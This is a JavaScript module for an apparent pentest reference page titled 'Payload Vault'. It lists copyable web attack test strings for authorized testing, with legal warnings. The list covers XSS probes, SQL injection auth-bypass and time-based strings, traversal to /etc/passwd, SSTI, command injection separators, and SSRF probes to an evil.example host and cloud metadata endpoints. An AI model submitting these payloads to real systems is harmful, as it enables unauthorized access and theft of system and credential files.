import { el, copy, esc } from '../util.js';

const DATA = {
  XSS: {
    note: 'Cross-Site Scripting test strings. Use on fields you are authorized to test; confirm reflection/execution context first.',
    items: [
      ['<script>alert(1)</script>', 'Classic reflected probe'],
      ['"><img src=x onerror=alert(1)>', 'Attribute breakout via img'],
      ['<svg onload=alert(1)>', 'SVG event handler'],
      ["javascript:alert(1)", 'URI scheme (href/src sinks)'],
      ["'-alert(1)-'", 'JS string context breakout'],
      ['<iframe srcdoc="<script>alert(1)</script>">', 'srcdoc sandbox bypass test'],
      ['{{constructor.constructor("alert(1)")()}}', 'Client-side template (AngularJS-style)'],
    ],
  },
  'SQL Injection': {
    note: 'SQLi detection strings. Prefer parameterized confirmation; avoid destructive stacked queries on live data.',
    items: [
      ["' OR '1'='1", 'Boolean auth-bypass probe'],
      ["' OR 1=1-- -", 'Comment-terminated bypass'],
      ["admin'-- -", 'Username comment-out'],
      ["' UNION SELECT NULL-- -", 'Column count enumeration'],
      ["1 AND SLEEP(5)-- -", 'Time-based blind (MySQL)'],
      ["'||pg_sleep(5)-- -", 'Time-based blind (PostgreSQL)'],
      ["' AND 1=CONVERT(int,@@version)-- -", 'Error-based (MSSQL)'],
    ],
  },
  'Path Traversal / LFI': {
    note: 'Directory traversal & local file inclusion detection.',
    items: [
      ['../../../../etc/passwd', 'Unix traversal'],
      ['..%2f..%2f..%2fetc%2fpasswd', 'URL-encoded traversal'],
      ['....//....//etc/passwd', 'Filter-bypass doubling'],
      ['..\\..\\..\\windows\\win.ini', 'Windows traversal'],
      ['php://filter/convert.base64-encode/resource=index.php', 'PHP wrapper source disclosure'],
      ['/proc/self/environ', 'Process env (older LFI→RCE)'],
    ],
  },
  'SSTI': {
    note: 'Server-Side Template Injection polyglots — identify engine before escalating.',
    items: [
      ['${7*7}', 'JSP/EL detection → 49'],
      ['{{7*7}}', 'Jinja2/Twig detection → 49'],
      ['#{7*7}', 'Ruby/Thymeleaf detection'],
      ['${{7*7}}', 'Polyglot'],
      ["{{''.__class__.__mro__[1].__subclasses__()}}", 'Jinja2 class walk (lab only)'],
    ],
  },
  'Command Injection': {
    note: 'OS command injection separators & probes. Non-destructive confirmation only.',
    items: [
      [';id', 'Unix command chain'],
      ['| id', 'Pipe to command'],
      ['`id`', 'Backtick substitution'],
      ['$(id)', 'Subshell substitution'],
      ['& whoami', 'Windows chain'],
      ['127.0.0.1 && ping -c1 localhost', 'Blind confirmation via timing'],
    ],
  },
  'Open Redirect / SSRF': {
    note: 'Redirect & server-side request forgery probes.',
    items: [
      ['//evil.example', 'Protocol-relative redirect'],
      ['https://trusted@evil.example', 'Userinfo confusion'],
      ['http://169.254.169.254/latest/meta-data/', 'Cloud metadata (AWS IMDSv1)'],
      ['http://[::1]:80/', 'IPv6 loopback bypass'],
      ['http://127.0.0.1:0x50', 'Hex port notation'],
    ],
  },
};

export default {
  id: 'payloads', title: 'Payload Vault', icon: '💉',
  render(root) {
    const cats = Object.keys(DATA);
    root.append(
      el('div.page__head', {}, [el('div', {}, [
        el('div.kicker', { text: 'OFFENSIVE REFERENCE // AUTHORIZED ONLY' }),
        el('h1.page__h', { text: 'Payload Vault' }),
        el('p.page__desc', { text: 'Curated detection strings for manual web testing. Reference material — only submit these against targets within your authorized scope.' }),
      ])]),
      el('p.note.note--warn', { html: '<strong>Legal:</strong> submitting these to systems without authorization may constitute a criminal offense. You are responsible for your scope.' }),

      el('div.field', {}, [
        el('input.input', { id: 'pl-search', placeholder: '🔍  filter payloads…', spellcheck: 'false', oninput: filter }),
      ]),
      el('div.toolbar', { id: 'pl-tabs' },
        [el('div.seg', {}, cats.map((c, i) =>
          el('button', { class: i === 0 ? 'active' : '', dataset: { cat: c }, text: c, onClick: e => { selectCat(c); [...e.target.parentElement.children].forEach(b => b.classList.toggle('active', b === e.target)); } })))]),
      el('div', { id: 'pl-body' }),
    );
    selectCat(cats[0]);
  },
};

let activeCat = null;
function selectCat(c) { activeCat = c; render(); }
function filter() { render(); }

function render() {
  const body = document.getElementById('pl-body');
  const q = (document.getElementById('pl-search').value || '').toLowerCase();
  if (!body) return;
  body.innerHTML = '';

  const cats = q ? Object.keys(DATA) : [activeCat];
  let shown = 0;
  cats.forEach(cat => {
    const d = DATA[cat];
    const items = d.items.filter(([p, n]) => !q || p.toLowerCase().includes(q) || n.toLowerCase().includes(q));
    if (!items.length) return;
    shown += items.length;
    const panel = el('div.panel.panel--hud', { style: 'margin-bottom:16px' }, [
      el('div.panel__t', { text: cat.toUpperCase() }),
      el('p.note', { text: d.note }),
      el('div.list', {}, items.map(([p, n]) =>
        el('div.row', {}, [
          el('div.row__main', {}, [
            el('code.row__t', { style: 'font-family:var(--mono);color:var(--green);word-break:break-all', text: p }),
            el('p.row__s', { text: n }),
          ]),
          el('button.btn.btn--sm.btn--ghost', { text: '⧉ COPY', onClick: () => copy(p) }),
        ]))),
    ]);
    body.append(panel);
  });
  if (!shown) body.append(el('div.empty', { text: 'NO MATCHES' }));
}
